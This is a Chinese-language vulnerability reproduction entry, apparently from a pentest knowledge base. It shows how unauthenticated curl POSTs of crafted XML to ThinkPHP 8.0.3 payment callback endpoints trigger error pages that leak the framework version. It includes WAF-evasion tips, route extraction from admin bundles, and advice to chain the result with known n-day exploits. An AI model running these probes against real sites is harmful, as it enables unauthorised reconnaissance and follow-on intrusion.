# 支付回调端点零鉴权触发 ThinkPHP 8.0.3 异常页（版本 + 内部属性名泄露）

## 1. 指纹与适用面

- 后端 ThinkPHP 8.x，路由风格 `/payApi/<Controller>/<action>`，控制器名驼峰（`WeixinJspay`、`Epay`）；同类发卡/商城系统常见此命名。
- 异常页为 ThinkPHP 标准异常模板，可用于版本识别：
  - `<title>系统发生错误</title>`
  - `<div class="info"><h1>&lt;PHP 错误文案&gt;</h1></div>`
  - 页脚 `<p>...<sup>8.0.3</sup></p>` / `ThinkPHP V8.0.3`，css 内含 thinkphp.cn 官方手册链接。
- 与 KB#1（ThinkPHP 3.x 异常页识别法）同源思路，但 8.x 走 PATH_INFO 路由，不再有 `g=/m=/a=` 三元组。

## 2. 前置条件

- 目标 443 可达。
- **零账号、零 Cookie、零 Token、零签名**（本类端点无任何身份前置门）。
- **必须直连**：`curl --noproxy '*'`。经平台 mitm 代理访问该域 TLS 握手会直接 EOF（`curl` 返回 code=000），此时得到的全阴性结论无效。
- `-k` 容忍证书问题；`-4` 固定 IPv4。

## 3. 复现步骤

### 步骤 1（主证明）：微信回调端点 POST 任意 XML

```bash
curl -sS -k -4 --noproxy '*' -X POST \
  -H 'Content-Type: application/xml' \
  --data-binary '<xml><out_trade_no>x</out_trade_no></xml>' \
  "https://<TARGET_HOST>/payApi/WeixinJspay/notify" -D -
```

响应（HTTP 500）：

```html
<title>系统发生错误</title>
<div class="info"><h1>Undefined property: stdClass::$mchid</h1></div>
...
<p> ... <sup>8.0.3</sup> ... </p>   <!-- ThinkPHP V8.0.3 -->
```

说明：请求体未带任何签名、也没有 `mchid`，却已进入业务分支并读取 `$obj->mchid`。

**配套对照（很关键，别把 200 误判为不存在）**：同端点 GET 无 body 返回 HTTP 200 纯文本 `parse xml error` —— 说明它直接读 `php://input` 用 simplexml 解析，未做 Content-Type 校验，端点存活。

### 步骤 2（第二独立端点复核）：Epay 回调无参数即 500

```bash
curl -sS -k -4 --noproxy '*' "https://<TARGET_HOST>/payApi/Epay/notify"
```

响应（HTTP 500）：

```html
<div class="info"><h1>variable type error： boolean</h1></div>
... ThinkPHP V8.0.3
```

两个互不相干的端点回同一套错误模板 + 同一版本行 ⇒ 排除单点偶发。

### 步骤 3（字段级迭代）：证明"固定崩在 $mchid"而非字段缺失

按以下顺序向 `WeixinJspay/notify` 递进投递（每步只加字段），共 9 组：

1. 基础 5 字段（return_code/result_code/out_trade_no/total_fee/transaction_id）
2. + `mchid`
3. + `appid`
4. + `nonce_str`
5. + `sign`（32 个 0）
6. + `sign`（空值）
7. 去掉 `sign`
8. 最小 `mchid` + `sign`
9. 全字段 15 项（含 `mch_id` / `openid` / `time_end` / `fee_type` / `trade_type` / `bank_type` / `cash_fee`）

全字段报文示例（占位值，可原样使用）：

```xml
<xml>
  <return_code>SUCCESS</return_code>
  <result_code>SUCCESS</result_code>
  <out_trade_no>PROBE0001</out_trade_no>
  <total_fee>1</total_fee>
  <transaction_id>WXPROBE0001</transaction_id>
  <mchid>1000</mchid>
  <appid>wxprobe</appid>
  <nonce_str>abc</nonce_str>
  <sign>00000000000000000000000000000000</sign>
  <mch_id>1000</mch_id>
  <openid>o1</openid>
  <time_end>20261110210000</time_end>
  <fee_type>CNY</fee_type>
  <trade_type>JSAPI</trade_type>
  <bank_type>CFT</bank_type>
  <cash_fee>1</cash_fee>
</xml>
```

**9 组全部返回同一 `Undefined property: stdClass::$mchid`**（错误文案逐字节相同），说明该分支在验签之前就固定崩在属性读取处（对象属性与数组键混用），不是"少字段偶发"。

## 4. 判据

命中（版本泄露成立）需同时满足：

1. HTTP 500 且 body 含 `系统发生错误` 模板；
2. 含具体 PHP 错误文案（`Undefined property: stdClass::$mchid` 或 `variable type error`）；
3. 页脚回显 `ThinkPHP V8.0.3`。

证伪条件（任一触发即不成立）：

- 错误页不回显版本行，或只返回通用 500 / 自定义错误页；
- 补入 `mchid` 后错误推进到下一字段（说明只是字段缺失，不是固定崩点）。

## 5. 影响边界（定级依据）

- 泄露物：框架**精确版本**、单条内部属性名、代码分支位置特征；**无**栈帧、绝对路径、SQL、配置、密钥。
- 不具备任何状态写入能力：全部 9 组尝试后目标订单 `status` 仍为 0。
- 不构成命令执行、任意文件读取或鉴权绕过。
- 附带业务影响：微信 Jspay 通道回调在验签前崩溃 ⇒ 该通道回调实际不可用，真实买家若选此通道可能无法自动完成支付回调（需真实支付才能证实）。

## 6. 失败时的常见原因

| 现象 | 原因 | 处理 |
| --- | --- | --- |
| `curl` 返回 000 / TLS EOF | 走了 mitm 代理 | 加 `--noproxy '*'`，并清掉 `http_proxy/https_proxy/all_proxy` 大小写全部变量 |
| GET 返回 200 纯文本 `parse xml error` | 该端点要读 body | 用 POST + `--data-binary` + `Content-Type: application/xml`，别当成不存在 |
| 404 / HTML 首页 | 路由前缀或控制器名不对 | 从管理端 SPA bundle 里 grep `payApi/[A-Za-z/]*` 重新提取路径；注意驼峰大小写 |
| 502 / 挑战页 | 前置 CDN/WAF 拦截 | 换出口、降频、串行 ≥2s |
| 500 但无版本行 | 生产模式（app_debug 关）/ 自定义异常页 | 版本泄露不成立，但"未鉴权进入业务代码"仍可单独记录 |

## 7. 后续衔接

- 拿到确定版本 `ThinkPHP V8.0.3` 后按 Nday 逐条比对（TP8 的已知面集中在多语言/模板/反序列化与调试模式组件），不要盲打 TP3/TP5 的 payload。
- 若目标同时存在后台面，可与同族条目（秋风发卡 adminApi 未鉴权）串起来做后台面测绘。
- 本端点不具备写能力，不要在此处反复尝试伪造支付回调入账——纯属浪费时间。